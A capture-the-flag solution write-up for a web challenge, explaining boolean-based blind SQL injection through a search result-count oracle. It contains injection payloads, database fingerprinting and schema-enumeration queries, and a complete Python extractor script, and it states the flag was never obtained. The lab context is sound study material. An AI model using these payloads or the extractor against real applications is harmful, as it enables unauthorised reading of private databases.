# Blind Ledger — Solution

| | |
|---|---|
| **Category** | Web |
| **Points** | 300 |
| **Difficulty** | medium |
| **Type** | DynamicContainer (per-team web app, sign-in required) |
| **Status** | 📝 **Not run against a live instance.** The method follows from the challenge text. Route and parameter names marked *(discover)* must be read from the running app. |
| **Credentials** | `audit.reader` / `northstar-2026` |

## Flag

**Not obtained.** The instance flag has the form `PCC{` + 64 uppercase hex + `}`.

---

## Vulnerability / Concept

**Boolean-based blind SQL injection using a result-count oracle.**

The challenge says: *"Explore Meridian transaction search and archived audit records. **Search responses include result counts.**"*

The transaction search puts the search term into a SQL `WHERE` clause without parameterizing it. The page never prints data from other tables, which is why the injection is "blind". It does print **how many rows matched**, and that gives a one-bit oracle:

```
term%' AND (<condition>)-- -   →   count = N   if <condition> is TRUE
                                   count = 0   if <condition> is FALSE
```

Ask yes/no questions such as *"is the 1st character of the secret greater than 'M'?"* and you can extract any value, one bit at a time. A binary search needs about 7 requests per character. The flag is probably in the **archived audit records** table, which the low-privilege `audit.reader` account presumably cannot read through the UI.

---

## Step-by-step Procedure

### 0. Reach the instance and sign in

Open the instance link from BURAQ, or tunnel it locally:

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 8300
BASE=http://127.0.0.1:8300
```

Find the login form in a browser or with `curl -s $BASE/`, then log in and keep the session cookie:

```bash
# form login (adjust route/field names to the real form; include a CSRF field if the form has one)
curl -s -c jar.txt -b jar.txt -X POST $BASE/<login-route> \
     -d 'username=audit.reader&password=northstar-2026' -i | head -20
# or JSON login:
curl -s -c jar.txt -b jar.txt -X POST $BASE/<login-route> -H 'Content-Type: application/json' \
     -d '{"username":"audit.reader","password":"northstar-2026"}'
```

### 1. Locate the search request and the count

Run a normal search in the browser with DevTools → Network open, and note:
- the route and parameter *(discover)*, e.g. `GET /transactions/search?q=...` or `POST /api/search {"query": ...}`;
- where the count appears, e.g. `"count": 3`, `"total": 3`, or `3 results` in HTML.

Choose a search term `T` that returns **at least one** row (e.g. a merchant name visible in the default listing). Call its count `N`.

### 2. Confirm the injection and the oracle

```bash
S="$BASE/<search-route>"
curl -s -b jar.txt -G $S --data-urlencode "q=T"                       # count = N
curl -s -b jar.txt -G $S --data-urlencode "q=T'"                      # error or 0  (syntax broken → injectable)
curl -s -b jar.txt -G $S --data-urlencode "q=T%' AND (1=1)-- -"       # count = N   (TRUE)
curl -s -b jar.txt -G $S --data-urlencode "q=T%' AND (1=2)-- -"       # count = 0   (FALSE)
```

**Mind the wrapper.** A search box usually runs `... LIKE '%<q>%'`. The `-- -` comment removes the query's closing `%'`, so put the `%` back yourself (`T%' AND ...`). Without it the filter becomes `LIKE '%T'` ("ends with T") and the baseline count changes. If the term is compared with `=` instead, drop the `%`: `T' AND (1=1)-- -`. Without a comment, let the query's own quote close your payload: `T%' AND '1' LIKE '1` (TRUE) versus `T%' AND '1' LIKE '2` (FALSE). If `'` does nothing, try `"` or a numeric field (filters like `amount=`, `account=`).

From here on, `T%` is written as the prefix. Use whichever prefix produced count `N` above.

### 3. Fingerprint the database

Each request below returns count `N` only on the matching engine:

```
T%' AND sqlite_version() IS NOT NULL-- -       → SQLite
T%' AND @@version IS NOT NULL-- -              → MySQL/MariaDB
T%' AND version() LIKE 'PostgreSQL%'-- -       → PostgreSQL
```

### 4. Enumerate the schema through the oracle

Extract this string character by character (step 5 does it automatically):

- **SQLite:** `(SELECT group_concat(name) FROM sqlite_master WHERE type='table')`, then for the interesting table `(SELECT sql FROM sqlite_master WHERE name='<table>')`.
- **MySQL:** `(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())`, then `(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='<table>')`.
- **PostgreSQL:** `(SELECT string_agg(table_name, ',') FROM information_schema.tables WHERE table_schema='public')`.

Look for something like `audit_archive`, `archived_audit`, `audit_records`, `sealed`, `secrets`, with a column such as `note`, `payload`, `receipt`, `flag`.

### 5. Extract the flag

Target expression, for example: `(SELECT <column> FROM <archive_table> WHERE <column> LIKE 'PCC{%' LIMIT 1)`.

1. **Length:** binary-search `length(<expr>) > k`. Expect 69 (`PCC{` + 64 + `}`).
2. **Each character `i`:** binary-search `unicode(substr(<expr>, i, 1)) > m` on SQLite, or `ascii(substring(<expr>, i, 1)) > m` on MySQL/Postgres.

Since the flag body is uppercase hex, you can instead test the 16 candidates `0-9A-F` directly with `substr(...)= 'X'`. Binary search is still faster.

---

## Key Insight

The page never shows the secret, but it **counts** for you. Any yes/no question you can write in SQL turns into "N results" versus "0 results". The count turns the search box into a bit-by-bit reader for every table, including archived audit records that the UI does not show to `audit.reader`.

---

## Payload / Commands

### Single oracle request

```bash
curl -s -b jar.txt -G "$BASE/<search-route>" \
  --data-urlencode "q=T%' AND (SELECT unicode(substr(<column>,1,1)) FROM <archive_table> LIMIT 1)>77-- -"
```

### Automated extractor (requests; edit the CONFIG block)

```python
import re, requests

# ---------------- CONFIG ----------------
BASE   = "http://127.0.0.1:8300"
LOGIN  = ("/<login-route>", {"username": "audit.reader", "password": "northstar-2026"})
SEARCH = "/<search-route>"          # GET route; switch to s.post(...) below if the search is POST
PARAM  = "q"
PREFIX = "T%'"                      # term + wrapper that gives >= 1 row (see step 2); "T'" for '=' queries
DB     = "sqlite"                   # sqlite | mysql | postgres
# ----------------------------------------

s = requests.Session()
s.post(BASE + LOGIN[0], data=LOGIN[1])          # use json=LOGIN[1] for a JSON login

def count(q):
    r = s.get(BASE + SEARCH, params={PARAM: q})
    try:
        j = r.json()
        for k in ("count", "total", "results_count", "matches"):
            if k in j:
                return int(j[k])
    except ValueError:
        pass
    m = re.search(r"(\d+)\s+(?:result|match|record|transaction)", r.text, re.I)
    return int(m.group(1)) if m else -1

def wrap(cond):
    return f"{PREFIX} AND ({cond})-- -"

BASELINE = count(wrap("1=1"))
assert BASELINE > 0 and count(wrap("1=2")) == 0, "oracle not working: fix PREFIX (step 2)"

def true(cond):
    return count(wrap(cond)) == BASELINE

ORD = {"sqlite": "unicode(substr({e},{i},1))",
       "mysql": "ascii(substring({e},{i},1))",
       "postgres": "ascii(substring({e},{i},1))"}[DB]
LEN = {"sqlite": "length({e})", "mysql": "char_length({e})", "postgres": "length({e})"}[DB]

def bsearch(fmt, lo, hi):
    while lo < hi:
        mid = (lo + hi) // 2
        if true(fmt.replace("{mid}", str(mid))):   # replace(), not format(): expr may contain '{'
            lo = mid + 1
        else:
            hi = mid
    return lo

def extract(expr):
    n = bsearch(LEN.format(e=expr) + ">{mid}", 0, 4096)
    out = ""
    for i in range(1, n + 1):
        out += chr(bsearch(ORD.format(e=expr, i=i) + ">{mid}", 0, 0x10FFFF if DB == "sqlite" else 255))
        print(out)
    return out

# 1) schema
print(extract("(SELECT group_concat(name) FROM sqlite_master WHERE type='table')"))
# 2) after reading the schema, e.g.:
# flag = extract("(SELECT <column> FROM <archive_table> WHERE <column> LIKE 'PCC{%' LIMIT 1)")
# print(re.findall(r"PCC\{[0-9A-F]{64}\}", flag))
```

Use the information_schema expressions from step 4 for the schema query on MySQL or PostgreSQL. Searching the full Unicode range on SQLite costs about 21 requests per character. Lower `hi` to `127` if the data is ASCII.

---

## Verification

1. **Oracle sanity:** `T%' AND (1=1)-- -` gives the baseline count `N > 0` and `T%' AND (1=2)-- -` gives 0. If the two match, the parameter is not injectable (or the wrapper is wrong) and you need to fix that first.
2. **Extractor sanity:** extract a known value first, e.g. `sqlite_version()` or `(SELECT 'hello')`, and check that it reads back correctly.
3. **Flag format:** the recovered string matches `^PCC\{[0-9A-F]{64}\}$`, and its length from step 5.1 is 69.
4. **Cross-check:** confirm the whole value in one request:
   `T%' AND (SELECT count(*) FROM <archive_table> WHERE <column>='PCC{...}')=1-- -` → baseline count.
